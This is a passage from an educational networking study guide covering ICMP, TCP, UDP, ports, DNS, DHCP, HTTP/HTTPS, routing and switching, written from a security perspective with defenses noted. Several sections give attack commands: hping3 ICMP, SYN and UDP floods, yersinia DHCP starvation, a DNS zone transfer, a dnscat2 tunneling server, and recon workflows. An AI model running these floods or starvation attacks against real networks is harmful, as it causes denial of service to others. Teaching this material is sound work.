| **Smurf Attack** | Sending an Echo Request to a broadcast address with a spoofed source IP → the entire network sends replies to the victim (amplification) |
| **Ping of Death** | Sending an abnormally large ICMP packet to crash old systems (now patched in most systems) |
| **ICMP Tunneling** | Hiding data inside ICMP packets to bypass a firewall (a data exfiltration technique) |
| **ICMP Redirect Attack** | Manipulating the victim's routing table with fake "Redirect" messages |

```bash
hping3 -1 --flood 192.168.1.5    # ICMP flood test
```

**Security note:** ICMP is completely blocked in many environments — this causes `ping` and `traceroute` to fail, but this doesn't fully guarantee security, since other scanning methods (TCP/UDP-based) still work.

### 🎯 Cybersecurity Perspective

- **Reconnaissance:** Nmap's host discovery phase (`-sn`) uses ICMP Echo by default
- **Firewall fingerprinting:** Whether ICMP replies come back, which code is returned — gives information about firewall rules
- **Data exfiltration:** ICMP tunneling — can be used as a less-monitored channel to bypass DLP systems

### ✅ Key takeaways

1. TTL Exceeded mechanism = the basis of traceroute
2. Destination Unreachable Code 13 = a firewall is actively blocking
3. ICMP is often completely blocked in environments — this can lead to the mistaken conclusion of "host down"

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 10. TCP (Transmission Control Protocol)

### Three-Way Handshake

Before establishing a connection, TCP goes through a 3-step handshake process **to ensure reliability**:

```
Client → Server: SYN (seq=x)
Server → Client: SYN-ACK (seq=y, ack=x+1)
Client → Server: ACK (ack=y+1)
```

After this the connection moves to the **ESTABLISHED** state and real data exchange begins.

### Four-Way Termination

Closing a connection usually requires 4 steps (each side closes its own stream separately):

```
Client → Server: FIN
Server → Client: ACK
Server → Client: FIN
Client → Server: ACK
```

**Note:** Sometimes the server's ACK+FIN can be combined, reducing it to 3 steps.

### Sequence Numbers & Acknowledgements

- **Sequence Number** — the "sequence number" of each byte, showing which part of the sent data this is
- **Acknowledgement Number** — tells the receiver what it "expects next" (`ack = last received seq + 1`)

This mechanism ensures **reliable delivery** — lost packets are detected and resent.

### TCP Flags

| Flag | Function |
|---|---|
| **SYN** | Request to establish a connection |
| **ACK** | Acknowledgement of receipt |
| **FIN** | Orderly connection close |
| **PSH** | Deliver data to the application immediately (no buffer wait) |
| **RST** | Immediately, abruptly cut the connection |
| **URG** | Urgent data marker (rarely used) |

**Importance for Nmap:** Different flag combinations (SYN scan, FIN scan, XMAS scan) "trick" firewalls differently — so knowing these flags matters for scan strategy.

### Window Size

**What it is:** How much data the receiver can accept without waiting for an ACK — a flow control mechanism

Small window = slow, safe; large window = fast, but buffer overflow risk increases.

### MSS (Maximum Segment Size)

**What it is:** The maximum data (excluding header) a TCP segment can carry — usually `MTU - 40 bytes` (IP+TCP header)

On standard Ethernet: `1500 - 40 = 1460 bytes`

### TCP States

| State | Meaning |
|---|---|
| LISTEN | Server waiting for a connection |
| SYN-SENT | Client sent SYN, waiting for a reply |
| SYN-RECEIVED | Server received SYN, sent SYN-ACK |
| ESTABLISHED | Connection active, data flowing |
| FIN-WAIT | Closing has begun |
| TIME-WAIT | Closing complete, final cleanup pending |
| CLOSED | Connection fully closed |

```bash
netstat -ant   # show all TCP states
ss -tan        # faster modern alternative
```

### SYN Flood

**How it works:** The attacker sends many SYN packets but never sends the final ACK → the server fills up with **half-open** connections → no resources left for new real connections (DoS)

```bash
hping3 -S --flood -p 80 192.168.1.10
```

**Defense:** SYN Cookies — the server handles connection state via mathematical computation without storing it in memory.

### TCP Reset Attack

**How it works:** The attacker sends a spoofed **RST** packet (with the correct seq number) → the victim's active connection is abruptly cut

**Use:** Session disruption, ISP-level censorship

### ✅ Key takeaways

1. 3-way handshake = SYN → SYN-ACK → ACK
2. SYN Flood = exhausting server resources with half-open connections
3. TCP flags are the basis of Nmap scan types

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 11. UDP (User Datagram Protocol)

### Connectionless Communication

Unlike TCP, UDP does no handshake at all — it just sends the packet, without checking if it arrived. The "fire and forget" principle.

### UDP Header

Much simpler than TCP — just 8 bytes:

```
| Src Port | Dst Port | Length | Checksum |
| 2 byte   | 2 byte   | 2 byte | 2 byte   |
```

No sequence number, ACK, or flags — so the header is very lightweight.

### Advantages

- **Speed** — no handshake, no order checking, no retransmission → minimal latency
- **Low overhead** — small header, low resource use
- **Broadcast/multicast support** — TCP can't do this

### Disadvantages

- **Unreliability** — a packet can be lost, no warning arrives
- **Order confusion** — packets can arrive out of order, UDP doesn't fix this
- **No congestion control** — can easily congest the network

### Common Services

| Service | Port | Why UDP |
|---|---|---|
| DNS | 53 | Fast request-response, small packet |
| DHCP | 67/68 | No connection exists yet, TCP isn't possible |
| TFTP | 69 | Simple file transfer |
| SNMP | 161 | Monitoring, frequently sent small packets |
| VoIP/Video | variable | Real-time — waiting for an old packet is pointless |
| NTP | 123 | Time synchronization, speed matters |

### UDP Flood

**How it works:** Many UDP packets are sent to the target — for each packet the server must check "is this port open?", and if not it returns ICMP Destination Unreachable. This process exhausts server resources (CPU, bandwidth).

```bash
hping3 --udp --flood -p 53 192.168.1.10
```

**Amplification risk:** UDP-based services like DNS, NTP are exploited in **amplification attacks** — a small request creates a large response, directed at the victim using a spoofed source IP.

### ✅ Key takeaways

1. UDP = speed, TCP = reliability — that's the trade-off
2. No handshake → connectionless
3. DNS/NTP amplification attacks exploit this feature of UDP

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 12. Ports

### Port Ranges

| Category | Range | Purpose |
|---|---|---|
| **Well-Known Ports** | 0–1023 | Standard services (HTTP, SSH, DNS) — requires root privileges (on Linux) |
| **Registered Ports** | 1024–49151 | Registered by a company/application (e.g., MSSQL 1433) |
| **Dynamic/Private Ports** | 49152–65535 | Temporary, automatically chosen by the client (ephemeral ports) |

**Practical significance:** Nmap's default scan checks only the 1000 most common ports — for a full picture, `-p-` (all 65535 ports) is needed.

### Important Services — By Category

**🖥️ Remote Access & Management**

| Port | Protocol | Service | Security Note |
|---|---|---|---|
| 22 | TCP | SSH | Brute-force target, though it's encrypted itself |
| 23 | TCP | Telnet | **Cleartext** — now almost always considered a weakness |
| 3389 | TCP | RDP | BlueKeep (CVE-2019-0708), brute-force, credential stuffing |
| 5900 | TCP | VNC | Often left without a password/with a weak password |
| 5985 | TCP | WinRM | Key for lateral movement (PowerShell Remoting, `evil-winrm`) |

**🌐 Web**

| Port | Protocol | Service | Security Note |
|---|---|---|---|
| 80 | TCP | HTTP | Unencrypted — the battleground for SQLi, XSS, other web attacks |
| 443 | TCP | HTTPS | Encrypted, but TLS misconfiguration still carries risk |
| 8080 | TCP | HTTP Proxy / Alt Web | Admin panels, dev servers are often "forgotten" on this port |

**📁 File Transfer**

| Port | Protocol | Service | Security Note |
|---|---|---|---|
| 20/21 | TCP | FTP | Anonymous login, cleartext credentials |
| 69 | UDP | TFTP | **No** authentication at all |
| 445 | TCP | SMB | EternalBlue (CVE-2017-0144), a goldmine for enumeration |
| 2049 | TCP/UDP | NFS | The file system can be opened with weak export configuration |

**📧 Email**

| Port | Protocol | Service | Security Note |
|---|---|---|---|
| 25 | TCP | SMTP | Open relay, user enumeration (`VRFY`, `EXPN`) |
| 110 | TCP | POP3 | Cleartext (if SSL/TLS is absent) |
| 143 | TCP | IMAP | Cleartext (if SSL/TLS is absent) |

**🔧 Network Services**

| Port | Protocol | Service | Security Note |
|---|---|---|---|
| 53 | TCP/UDP | DNS | Zone transfer weakness, DNS tunneling |
| 67/68 | UDP | DHCP | DHCP Starvation, Rogue DHCP |
| 123 | UDP | NTP | Exploited in amplification attacks |
| 161 | UDP | SNMP | Default community strings (`public`/`private`) |

**🪟 Windows / Active Directory**

| Port | Protocol | Service | Security Note |
|---|---|---|---|
| 135 | TCP | RPC (MSRPC) | Starting point for Windows service enumeration |
| 137–139 | TCP/UDP | NetBIOS | Null session, share enumeration |
| 389 | TCP/UDP | LDAP | AD enumeration, cleartext bind possible |
| 636 | TCP | LDAPS | The encrypted version of LDAP |

**🗄️ Databases**

| Port | Protocol | Service | Security Note |
|---|---|---|---|
| 1433 | TCP | MSSQL | Default `sa` credential, RCE via `xp_cmdshell` |
| 1521 | TCP | Oracle | TNS listener poisoning |
| 3306 | TCP | MySQL | Default/weak root credentials |
| 5432 | TCP | PostgreSQL | Default credentials, RCE via `COPY FROM PROGRAM` |

### 🎯 Red Team Perspective

**Automatically think when you see these ports:**

| You see | Think |
|---|---|
| 21 open | Check anonymous login |
| 22 open | SSH version, brute-force potential |
| 139/445 open | Enumeration with `enum4linux`, `smbclient -L` |
| 161 open | Test community string with `snmpwalk` |
| 1433/3306/5432 open | Try default credentials |
| 3389 open | RDP screenshot/brute-force, check BlueKeep |
| 8080 open | Could be a hidden admin panel, dev/staging server |

```bash
nmap -sV -p 21,22,25,53,80,139,445,1433,3306,3389 192.168.1.0/24
```

**Important rule:** An open port itself isn't a weakness — the **version and configuration of the service behind it** creates the weakness. That's why `-sV` (version detection) is always an integral part of a port scan.

### ✅ Key takeaways

1. Well-Known (0-1023), Registered (1024-49151), Dynamic (49152-65535)
2. 445 (SMB), 3389 (RDP), 1433/3306/5432 (DBs) — the most frequently "golden" ports found in pentests
3. Open port ≠ weakness; version + configuration = the real risk

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 13. DNS (Domain Name System)

### What DNS Is and Why It's Needed

People remember domain names (`google.com`), but computers work with IP addresses (`142.250.185.78`). DNS acts as the **translator** between these two.

### DNS Hierarchy

DNS is a **tree structure**, from top to bottom:

```
                    . (Root)
                    |
        ┌───────────┼───────────┐
       .com        .org        .az
        |
    google.com
        |
    www.google.com
```

### Root Servers

**What they are:** The very top of the hierarchy — there are only **13 root server families** in the world (named A through M, each replicated across hundreds of physical locations via anycast)

**Their job:** They don't answer the query directly — they tell you "who manages this TLD (`.com`)"

### TLD (Top-Level Domain)

**What it is:** The rightmost part of a domain — `.com`, `.org`, `.az`, `.net`

**Types:**
- **gTLD** (generic) — `.com`, `.org`, `.net`
- **ccTLD** (country code) — `.az`, `.tr`, `.de`
- **TLD server** — shows which **authoritative server** that zone belongs to

### Authoritative Server

**What it is:** The server holding the **true, correct** data for a specific domain — the "final word" is here

**Example:** `google.com`'s authoritative server is only the DNS servers managed by Google — only they know the real IP of `www.google.com`.

### Recursive Resolver

**What it is:** The **intermediary** between the user's computer and the DNS hierarchy — it does all the "searching work" on behalf of the user

**Usually provided by:** The ISP, or a public resolver (Google `8.8.8.8`, Cloudflare `1.1.1.1`)

**Full Process Steps:**

```
1. You type "www.example.com" in the browser
2. Computer → Recursive Resolver: "What's the IP for www.example.com?"
3. Resolver → Root Server: "www.example.com?"
4. Root Server → Resolver: "I don't know, but ask the .com TLD server"
5. Resolver → .com TLD Server: "www.example.com?"
6. TLD Server → Resolver: "This is example.com's authoritative server"
7. Resolver → Authoritative Server: "www.example.com?"
8. Authoritative Server → Resolver: "Here's the IP: 93.184.216.34"
9. Resolver → Your computer: "93.184.216.34"
```

This whole process usually happens in **milliseconds**, because results are **cached** (stored).

```bash
dig www.google.com          # shows the full DNS resolution process
dig +trace www.google.com   # traces the whole hierarchy step by step
```

### DNS Records

| Record | Function | Example |
|---|---|---|
| **A** | Maps a domain to an IPv4 address | `example.com → 93.184.216.34` |
| **AAAA** | Maps a domain to an IPv6 address | `example.com → 2606:2800:220:1::` |
| **MX** | Shows the domain's email server | `example.com → mail.example.com (priority 10)` |
| **TXT** | Free text — for SPF, DKIM, domain verification | `v=spf1 include:_spf.google.com ~all` |
| **NS** | Which DNS server manages the domain | `example.com → ns1.example.com` |
| **SOA** | The zone's core data (admin email, version, refresh time) | — |
| **PTR** | **Reverse** conversion from IP to domain (reverse DNS) | `34.216.184.93.in-addr.arpa → example.com` |
| **CNAME** | "Aliases" one domain to another | `www.example.com → example.com` |
| **SRV** | Host+port info for a specific service | `_sip._tcp.example.com` |

```bash
dig example.com MX     # query a specific record type
dig example.com TXT
dig -x 93.184.216.34   # reverse lookup (PTR)
```

### Security — DNS Enumeration

**What it is:** Gathering maximum DNS information about a target domain — subdomains, mail servers, IP ranges

```bash
dnsrecon -d example.com
dnsenum example.com
sublist3r -d example.com          # subdomain search
amass enum -d example.com          # more powerful, passive+active recon
```

**Why it matters:** Subdomains often lead to forgotten, poorly protected test/dev servers (`dev.example.com`, `staging.example.com`) — these expand the attack surface.

### Security — Zone Transfer

**What it is:** The mechanism for transferring **all zone data** between DNS servers (AXFR)

**Weakness:** If the authoritative server isn't configured properly, **anyone** can send a zone transfer request and get the entire domain structure in one go.

```bash
dig axfr @ns1.example.com example.com
```

**Security note:** This is DNS's most classic misconfiguration weakness — a properly configured server allows zone transfer only to authorized secondary DNS servers.

### Security — DNS Poisoning (Cache Poisoning)

**What it is:** "Injecting" a **fake** DNS response into a resolver's cache — even if the user types the correct domain name, they get redirected to a fake IP

**How it's possible:** DNS traditionally runs over UDP, and the query ID is only 16-bit — with proper timing, a fake response can be sent **before** the real response (in environments without DNSSEC)

**Defense:** **DNSSEC** — digitally signs DNS responses, mathematically making forgery impossible

### Security — DNS Tunneling

**What it is:** Hiding ordinary data (files, commands) inside DNS query/response packets

**Why it works:** Almost all firewalls allow DNS traffic (port 53) — this makes it an attractive channel for **data exfiltration** and **C2 (Command & Control)**.

```bash
dnscat2-server example.com
```

**Detection:** An abnormal number of DNS queries, unusually long subdomains — these patterns are monitored in SIEMs.

### 🎯 Red Team Workflow Example

```bash
subfinder -d example.com -o subs.txt
dig axfr @ns1.example.com example.com
httpx -l subs.txt
dig example.com TXT
```

### ✅ Key takeaways

1. DNS hierarchy: Root → TLD → Authoritative — the Recursive Resolver does this lookup on your behalf
2. A/AAAA (IP), MX (email), TXT (verification/SPF), NS (managing server), PTR (reverse lookup)
3. Zone transfer misconfiguration = exposure of the entire domain structure
4. DNS tunneling is one of the most commonly used covert channels for bypassing firewalls

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 14. DHCP (Dynamic Host Configuration Protocol)

### What DHCP Is

A protocol that **automatically** provides a new device joining the network with an IP address, subnet mask, default gateway, and DNS server information.

### DORA Process

DHCP works via a 4-step process — remembered as **DORA**:

```
Client                                    DHCP Server
  |                                             |
  |──── 1. DISCOVER (broadcast) ──────────────>|
  |                                             |
  |<──── 2. OFFER ──────────────────────────────|
  |                                             |
  |──── 3. REQUEST (broadcast) ────────────────>|
  |                                             |
  |<──── 4. ACKNOWLEDGE ─────────────────────────|
```

| Step | Who sends | Type | Function |
|---|---|---|---|
| **Discover** | Client | Broadcast | Announcement: "I need an IP" |
| **Offer** | Server | Unicast/Broadcast | Offers an available IP |
| **Request** | Client | Broadcast | Formally accepts the offer (broadcast — so other servers withdraw their offers) |
| **Acknowledge** | Server | Unicast/Broadcast | Final confirmation, configuration data delivered |

```bash
sudo dhclient -v eth0    # manually run the DHCP process on Linux
```

### Lease

**What it is:** The **temporary** nature of an assigned IP address — the "lease" expires after a set time

**How it works:**
- At half the lease time, the client automatically sends a **renew** request
- If renewal isn't received, the IP returns to the DHCP pool once the lease expires

### Reservation

**What it is:** Always giving the same IP to a specific device (based on MAC address) — behaves like static even though it's dynamic

**Use:** Printers, servers — using the convenience of DHCP while ensuring the IP stays fixed

### DHCP Starvation

**How it works:** The attacker sends many DISCOVER packets with fake MAC addresses → the DHCP server's entire IP pool is exhausted → no IPs remain for legit devices (DoS)

```bash
yersinia dhcp -attack 1    # DHCP starvation tool
```

**Next step (in the attack chain):** After the IP pool is exhausted, the attacker sets up their own **Rogue DHCP** server.

### Rogue DHCP

**What it is:** An unauthorized fake DHCP server set up by an attacker

**How it works:** The client sends a broadcast DISCOVER → **both the legit and the rogue server** send an OFFER → the client accepts whichever offer responds **fastest** → the rogue server sets itself as the **default gateway** for the client

**Result:** All client traffic passes through the attacker's device → MITM, credential harvesting, DNS spoofing

### 📊 Attack Chain Summary

```
1. DHCP Starvation → exhaust the legit server's pool
2. Set up a Rogue DHCP Server → announce yourself as the gateway
3. Clients getting new IPs automatically get redirected to the attacker
4. MITM begins → traffic interception, credential theft
```

### 🛡️ Defense Measures

| Measure | How it works |
|---|---|
| **DHCP Snooping** | On managed switches — only allows DHCP server responses from authorized ports |
| **Port Security** | Limits how many MAC addresses can appear on one port |
| **Official server monitoring** | Regularly checking how many DHCP servers are active on the network |

### ✅ Key takeaways

1. DORA = Discover → Offer → Request → Acknowledge
2. Reservation = a fixed IP tied to a MAC, within the dynamic mechanism
3. DHCP Starvation + Rogue DHCP = the classic LAN-based MITM attack chain
4. DHCP Snooping — the primary defense mechanism against these attacks

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 15. HTTP (HyperText Transfer Protocol)

### HTTP Request Structure

```
GET /login.php?user=admin HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0
Cookie: session_id=abc123
Content-Type: application/json

{"key": "value"}
```

| Part | Function |
|---|---|
| **Request Line** | Method + Path + HTTP version |
| **Headers** | Metadata (host, cookie, content-type) |
| **Body** | Data sent (in POST/PUT) |

### HTTP Response Structure

```
HTTP/1.1 200 OK
Content-Type: text/html
Set-Cookie: session_id=xyz789; HttpOnly
Content-Length: 1256

<html>...</html>
```

| Part | Function |
|---|---|
| **Status Line** | HTTP version + status code + message |
| **Headers** | Server, cookie, content type information |
| **Body** | The actual returned content (HTML, JSON) |

### Methods

| Method | Function | Security Note |
|---|---|---|
| **GET** | Retrieve data | Parameters appear in the URL — sensitive data shouldn't be in a GET |
| **POST** | Send/create data | Sent in the body, but still sniffable on unencrypted HTTP |
| **PUT** | Update/create a resource | Can lead to unauthorized file uploads without proper authz |
| **DELETE** | Delete a resource | Can be dangerous combined with CSRF |
| **HEAD** | Get headers only (no body) | Used for quick checks during reconnaissance |
| **OPTIONS** | Ask which methods the server supports | Useful for mapping the attack surface |
| **PATCH** | Partially update a resource | — |
| **TRACE** | Debug — echoes back the sent request | Exploited in **XST** attacks, should usually be disabled |
| **CONNECT** | Establish a proxy tunnel (for HTTPS) | — |

```bash
curl -X OPTIONS https://example.com -i     # which methods does the server support?
curl -X TRACE https://example.com -i       # check whether TRACE is active
```

### Headers

**Request Header examples:**

| Header | Function |
|---|---|
| `Host` | Which domain the request is going to |
| `User-Agent` | Client's browser/OS information |
| `Authorization` | Auth token/credential |
| `Cookie` | Session information |
| `Referer` | Which page it came from |
| `X-Forwarded-For` | Original client IP (behind a proxy) — **can be spoofed** |

**Response Header examples:**

| Header | Function |
|---|---|
| `Set-Cookie` | Sets a new session/cookie |
| `Server` | Server software and version — **golden information in reconnaissance** |
| `X-Powered-By` | Backend technology — used for version-specific CVE searches |
| `Content-Security-Policy` | Defense rules against XSS |
| `Strict-Transport-Security` | HSTS — prohibits downgrading to HTTP |

```bash
curl -I https://example.com    # show only the response headers (first step for fingerprinting)
```

### Cookies

**What they are:** A small piece of data sent by the server to the client, returned in subsequent requests — for maintaining state (since HTTP itself is **stateless**)

**Important attributes:**

| Attribute | Function | Security Significance |
|---|---|---|
| `HttpOnly` | Prevents JavaScript from accessing the cookie | Prevents cookie theft via XSS |
| `Secure` | Sent only over HTTPS | Reduces sniffing risk on HTTP |
| `SameSite` | Restricts cookie sending on cross-site requests | Defense against CSRF attacks |
| `Expires/Max-Age` | Cookie lifetime | — |

### Sessions

**What it is:** A server-side mechanism tracking a user's "logged in" status — the cookie usually only carries the **session ID**

**Weaknesses:**
- **Session Fixation** — the attacker "plants" a pre-known session ID on the victim
- **Session Hijacking** — stealing an active session ID (via XSS, sniffing, weak random generation)

### Authentication

| Type | How it works | Weakness |
|---|---|---|
| **Basic Auth** | `Authorization: Basic base64(user:pass)` | This is base64 encoding, not encryption — easily decoded |
| **Digest Auth** | The password's hash is sent | Better than Basic, rarely used now |
| **Bearer Token** | `Authorization: Bearer <token>` (usually JWT) | If the token is stolen, it gives full access until expiry |
| **API Key** | A fixed key in a header/URL parameter | Appears in logs if in the URL |
| **OAuth 2.0** | Third-party authentication | Redirect URI manipulation, token leak risks |

```bash
curl -u admin:password https://example.com/api
echo "YWRtaW46cGFzc3dvcmQ=" | base64 -d
```

### Status Codes

| Category | Meaning | Examples |
|---|---|---|
| **1xx** | Informational | 100 Continue |
| **2xx** | Success | 200 OK, 201 Created, 204 No Content |
| **3xx** | Redirection | 301 Moved Permanently, 302 Found, 304 Not Modified |
| **4xx** | Client error | 400 Bad Request, 401 Unauthorized, 403 Forbidden, 404 Not Found |
| **5xx** | Server error | 500 Internal Server Error, 502 Bad Gateway, 503 Service Unavailable |

**Important distinction for pentesting:**
- **401** = "You haven't proven who you are"
- **403** = "I know who you are, but you don't have permission"
- **500** often leaks stack traces, debug information

```bash
ffuf -u https://example.com/FUZZ -w wordlist.txt -mc 200,403,500
```

### Keep-Alive

**What it is:** The ability to send **multiple** HTTP request-responses over a single TCP connection

**Header:** `Connection: keep-alive`

**Security note:** Keep-Alive connections can be exploited in complex attacks like **HTTP Request Smuggling**.

### 🎯 Red Team Workflow Example

```bash
curl -I https://example.com
curl -X OPTIONS https://example.com -i
ffuf -u https://example.com/FUZZ -w common.txt -mc 200,301,403
curl -I https://example.com | grep -i set-cookie
```

### ✅ Key takeaways

1. HTTP is stateless — cookies/sessions solve this problem
2. `HttpOnly` + `Secure` + `SameSite` is the minimum security standard for cookies
3. 401 = don't know who you are, 403 = know who you are but no permission
4. `Server`/`X-Powered-By` headers are the first place looked at for version fingerprinting

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 16. HTTPS (HTTP Secure)

### SSL (Secure Sockets Layer)

**What it is:** HTTPS's first encryption protocol — versions SSL 1.0, 2.0, 3.0 exist, **all now obsolete and not considered secure**

**Status today:** The term SSL is still used colloquially, but the actual protocol now is **TLS**. SSL 3.0 was completely abandoned due to the POODLE vulnerability (2014).

### TLS (Transport Layer Security)

**What it is:** SSL's successor, the standard for modern encrypted communication

| Version | Status |
|---|---|
| TLS 1.0 | Obsolete |
| TLS 1.1 | Obsolete |
| TLS 1.2 | Still widely used, considered secure |
| TLS 1.3 | Current standard — faster, more secure |

```bash
openssl s_client -connect example.com:443 -tls1_2
nmap --script ssl-enum-ciphers -p 443 example.com
```

### TLS Handshake (TLS 1.2 example)

```
Client                                          Server
  |──── ClientHello ──────────────────────────>|
  |<──── ServerHello + Certificate ────────────────|
  |──── Client Key Exchange ───────────────────>|
  |──── Change Cipher Spec + Finished ─────────>|
  |<──── Change Cipher Spec + Finished ───────────|
  |═══ Encrypted communication begins ═══════|
```

**Step-by-step meaning:**
1. **ClientHello** — the client states which TLS version/ciphers it supports
2. **ServerHello + Certificate** — the server sends its certificate
3. **Key Exchange** — both sides agree on a shared **session key**
4. **Finished** — the handshake is confirmed, all traffic is encrypted from here on

**TLS 1.3 difference:** The handshake is down to 1 round-trip (1-RTT), in some cases 0-RTT — faster, and old/weak ciphers are completely removed.

### Certificate Chain

**What it is:** The **chain of trust** that proves a certificate's validity:

```
Root CA (self-signs, pre-installed in the browser)
    |
Intermediate CA (signed by the Root)
    |
Server Certificate (signed by the Intermediate)
```

**Why an Intermediate exists:** The Root CA's private key is **extremely** sensitive — it isn't used directly. The Intermediate CA plays an "in-between" role.

```bash
openssl s_client -connect example.com:443 -showcerts | grep -A2 "subject\|issuer"
```

### Certificate Validation

| Check | What it ensures |
|---|---|
| **Chain of Trust** | Can the certificate be traced back to a trusted Root CA |
| **Expiry Date** | The certificate hasn't expired |
| **Domain Match (CN/SAN)** | The certificate was really issued for this domain |
| **Revocation Status** | The certificate hasn't been revoked (CRL/OCSP) |
| **Signature** | The CA's signature is cryptographically correct |

**Attack perspective:**
- MITM with a self-signed certificate (Burp Suite, mitmproxy)
- Certificate pinning bypass — the main obstacle in mobile pentesting (bypassed with Frida)

```bash
openssl x509 -in cert.pem -noout -dates
```

### HSTS (HTTP Strict Transport Security)

**What it is:** The server telling the browser "always visit me only via HTTPS"

```
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
```

**Why it's needed:** Without HSTS, if a user types `http://` for the first time, a brief unencrypted request goes out — this window is an open door for **SSL Stripping** attacks.

### Perfect Forward Secrecy (PFS)

**What it is:** The principle of using a **unique, temporary** key for each session — even if the server's long-term private key is compromised, **past** traffic cannot be decrypted

**How it's achieved:** **ECDHE** (Elliptic Curve DHE) key exchange — a new key pair is generated at every handshake

**Why it's critical:** The main defense against the "harvest now, decrypt later" strategy.

```bash
nmap --script ssl-enum-ciphers -p 443 example.com | grep -i ECDHE
```

### 🎯 Red Team Workflow Example

```bash
nmap --script ssl-enum-ciphers -p 443 example.com
openssl s_client -connect example.com:443 -showcerts
curl -I https://example.com | grep -i strict-transport
testssl.sh example.com
```

**Historical weaknesses:** Heartbleed (CVE-2014-0160), POODLE, BEAST/CRIME/BREACH

### ✅ Key takeaways

1. SSL is already dead, TLS 1.2/1.3 should be used
2. Certificate chain: Root → Intermediate → Server certificate
3. HSTS = prevents even the first HTTP request from happening
4. PFS (ECDHE) = the main defense against "harvest now, decrypt later" attacks

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 17. Routing

### Routing Table

**What it is:** A table stored in the router's memory holding information on "which path to take to which network"

```bash
ip route show      # Linux
route print         # Windows
show ip route       # Cisco IOS
```

**Selection rule:** The router always selects the **most specific** path (longest prefix match).

### Default Gateway

**What it is:** The "last resort" address the router sends to when it can't find any specific matching path in its routing table

**Security note:** The default gateway is the main target of ARP spoofing — all outbound traffic passes through it.

### Static Routing

**What it is:** Paths are configured **manually** by the admin

```bash
ip route add 10.0.0.0/24 via 192.168.1.254
```

| Advantage | Disadvantage |
|---|---|
| Simple, effective on small networks | Management becomes difficult on large networks |
| Low resource use | Must be updated manually |

### Dynamic Routing

**What it is:** Routers exchange information **automatically** among themselves

| Advantage | Disadvantage |
|---|---|
| Can scale | Requires more resources |
| Automatic failover | Open to protocol-level attacks |

### Routing Protocols

**RIP** — Metric: Hop count (max 15). Oldest, simplest. Versions without authentication are open to spoofing.

**OSPF** — Metric: Cost. Link-state protocol, widely used in enterprise networks. Supports MD5 authentication.

**BGP** — Metric: Path attributes. **The protocol that runs the internet itself**. **BGP Hijacking** — an ISP can falsely announce ownership of an IP range.

```bash
whois -h whois.radb.net 8.8.8.0/24
```

### NAT (Network Address Translation)

**What it is:** Converting private IPs to a public IP when going out to the internet

```
Inside LAN:  192.168.1.5:54321  →  NAT  →  Public: 203.0.113.10:54321
```

**Security perspective:** NAT isn't a firewall, but gives a protective effect as a side effect.

### PAT (Port Address Translation)

**What it is:** Sharing one public IP among many internal devices using port numbers (NAT Overload)

```
192.168.1.5:54321  →  203.0.113.10:60001
192.168.1.6:54321  →  203.0.113.10:60002
```

### 🎯 Red Team Perspective

```bash
ip route
netstat -rn
arp -a
```

Reading the routing table on a compromised host is the first step in planning lateral movement. **Pivoting** (chisel, ligolo-ng, SSH port forwarding) is needed to reach devices behind NAT.

### ✅ Key takeaways

1. Static = manual, simple; Dynamic (RIP/OSPF/BGP) = automatic, scalable
2. Default gateway = the final address all "unknown" traffic goes to
3. NAT = IP translation, PAT = multiple devices sharing one IP via ports
4. Reading the routing table on a compromised host is the first step of lateral movement

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 18. Switching

### MAC Learning

```
1. A frame enters the switch (e.g., from Port 3)
2. The switch looks at the frame's Source MAC address
3. Writes the pair "This MAC → Port 3" to the CAM table
4. Next time a packet needs to go to this MAC, it's sent directly to Port 3
```

**If the destination MAC isn't in the table:** The switch **floods** — sends the packet to all ports.

```bash
show mac address-table    # Cisco IOS
```

### VLAN (Virtual LAN)

**What it is:** Logically dividing one physical switch into several separate networks — each VLAN is its own **broadcast domain**

**Why it's needed:** Segmentation, security, performance

```
VLAN 10 = Accounting (192.168.10.0/24)
VLAN 20 = IT department (192.168.20.0/24)
VLAN 30 = Guest Wi-Fi (192.168.30.0/24)
```

A Layer 3 device (router) is needed for different VLANs to talk directly to each other (**Inter-VLAN Routing**).

```bash
vlan 10
 name Accounting
interface fa0/1
 switchport mode access
 switchport access vlan 10
```

### Trunk

**What it is:** A port that carries traffic for multiple VLANs over a single physical link

**802.1Q Tagging:** A VLAN tag is added to every frame passing through a trunk port.

```bash
interface gi0/1
 switchport mode trunk
 switchport trunk allowed vlan 10,20,30
```

**Security weakness — VLAN Hopping:**
1. **Switch Spoofing** — the attacker sends DTP messages to turn their own port into a trunk
2. **Double Tagging** — adding two VLAN tags to a frame to sneak into the target VLAN

**Defense:** `switchport nonegotiate`, assigning the native VLAN to an unused VLAN.

### Access Port

**What it is:** A port belonging to only one VLAN — end-user devices connect here

```bash
interface fa0/2
 switchport mode access
 switchport access vlan 20
```

### STP (Spanning Tree Protocol)

**Problem:** Redundant links → no TTL at Layer 2 → if a loop forms, a broadcast frame circulates forever → **Broadcast Storm**

**STP's solution:** Detects redundant links, elects a Root Bridge, **blocks** unnecessary links, automatically activates them if the primary link fails.

**Port States:** Blocking → Listening → Learning → Forwarding (+ Disabled)

**Security weakness — STP Manipulation:** Declaring yourself the Root Bridge with fake BPDU messages → MITM position

**Defense:** **BPDU Guard**

```bash
interface fa0/2
 spanning-tree bpduguard enable
```

### Port Security

**What it is:** A feature limiting the number/list of MAC addresses allowed on a switch port

```bash
interface fa0/1
 switchport port-security
 switchport port-security maximum 2
 switchport port-security mac-address sticky
 switchport port-security violation shutdown
```

| Violation Mode | Behavior |
|---|---|
| **Protect** | Just blocks |
| **Restrict** | Blocks + log/alert |
| **Shutdown** | Completely shuts down the port (default) |

**Bypass:** Can be bypassed via MAC spoofing — so it's recommended to use it together with 802.1X.

### 🎯 Red Team Perspective

| Attack | Target | Result |
|---|---|---|
| VLAN Hopping | Trunk/DTP misconfiguration | Unauthorized access to other VLANs |
| STP Manipulation | Lack of BPDU authentication | MITM |
| Port Security Bypass | MAC-only authentication | Rogue device connection |
| MAC Flooding | CAM table limit | Switch acts like a hub |

### ✅ Key takeaways

1. VLAN = logical segmentation, Trunk = carrying multiple VLANs on one link (802.1Q)
